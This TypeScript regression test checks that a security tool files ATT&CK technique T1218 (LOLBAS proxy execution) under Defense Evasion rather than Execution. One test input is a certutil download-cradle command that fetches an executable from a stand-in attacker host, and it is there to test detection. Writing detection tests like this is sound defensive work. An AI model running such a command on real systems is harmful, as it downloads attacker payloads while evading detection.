/**
 * Regression: T1218 (System Binary Proxy Execution / LOLBAS) must map to the
 * DEFENSE EVASION tactic (TA0005), not Execution (TA0002).
 *
 * ATT&CK classifies T1218 and all its sub-techniques (rundll32, regsvr32,
 * mshta, certutil, bitsadmin, …) under Defense Evasion — the point of proxying
 * execution through a trusted/signed binary is to EVADE detection. The AI
 * library (mitreAttackLibrary.MITRE_TACTICS) had it filed under Execution, so:
 *   - matchMitrePatterns() stamped mitreTacticId "TA0002" onto auto-tagged
 *     alerts (realtimePipeline fallback path writes m.tactic.id verbatim);
 *   - lib/killChain's technique→tactic map (derived from that library) placed
 *     the 30+ out-of-box T1218 rules in the Execution kill-chain phase instead
 *     of Defense Evasion in the offense kill-chain endpoint.
 * The authoritative MITRE_FRAMEWORK catalog (mitreCoverageRoutes) already
 * listed T1218 under TA0005; this pins the two catalogs into agreement.
 */
if (!process.env.DATABASE_URL) process.env.DATABASE_URL = "postgres://ci:ci@127.0.0.1:5432/ci_novalue";
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "0123456789abcdef0123456789abcdef";

let passed = 0, failed = 0;
function ok(cond: boolean, msg: string) {
  if (cond) { passed++; console.log(`  ✓ ${msg}`); }
  else { failed++; console.log(`  ✗ FAIL: ${msg}`); }
}

const { tacticForTechnique, tacticsForTechniques } = await import("../server/lib/killChain.ts");
const { matchMitrePatterns, MITRE_TACTICS } = await import("../server/mitreAttackLibrary.ts");

console.log("\n=== technique → tactic map (lib/killChain, derived from MITRE_TACTICS) ===");
{
  ok(tacticForTechnique("T1218") === "TA0005",
    "T1218 base → Defense Evasion (TA0005), not Execution");
  ok(tacticForTechnique("T1218.010") === "TA0005",
    "sub-technique T1218.010 (regsvr32) → Defense Evasion (TA0005)");
  ok(tacticForTechnique("T1218.011") === "TA0005",
    "sub-technique T1218.011 (rundll32) → Defense Evasion (TA0005)");
  ok(tacticForTechnique("t1218") === "TA0005",
    "lowercase t1218 normalizes → Defense Evasion (TA0005)");
  // Sanity: a genuine Execution technique still maps to Execution.
  ok(tacticForTechnique("T1059.001") === "TA0002",
    "control: T1059.001 (PowerShell) still → Execution (TA0002)");
}

console.log("\n=== offense kill-chain phase mapping ===");
{
  const phases = tacticsForTechniques(["T1218"]);
  ok(phases.length === 1 && phases[0] === "TA0005",
    "an alert tagged T1218 lands in the Defense Evasion phase");
  ok(!tacticsForTechniques(["T1218", "T1218.010"]).includes("TA0002"),
    "no T1218 variant leaks into the Execution phase");
}

console.log("\n=== library structure: T1218 lives under Defense Evasion ===");
{
  const execTactic = MITRE_TACTICS.find((t: any) => t.id === "TA0002");
  const deTactic = MITRE_TACTICS.find((t: any) => t.id === "TA0005");
  ok(!!execTactic && !execTactic!.techniques.some((x: any) => x.id === "T1218"),
    "T1218 is NOT in the Execution tactic's technique list");
  ok(!!deTactic && deTactic!.techniques.some((x: any) => x.id === "T1218"),
    "T1218 IS in the Defense Evasion tactic's technique list");
}

console.log("\n=== matchMitrePatterns tags LOLBAS activity as Defense Evasion ===");
{
  // A classic LOLBAS download-cradle log line that matches a T1218 pattern.
  const matches = matchMitrePatterns("certutil.exe -urlcache -split -f http://evil.example/x.exe payload.exe");
  const t1218 = matches.find((m: any) => m.technique.id === "T1218");
  ok(!!t1218, "certutil -urlcache line matches T1218");
  ok(!!t1218 && t1218.tactic.id === "TA0005",
    "matched T1218 carries tactic TA0005 (Defense Evasion), so the alert is tagged correctly");
  ok(!!t1218 && t1218.tactic.id !== "TA0002",
    "matched T1218 is NOT tagged Execution (TA0002)");
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed > 0) process.exit(1);
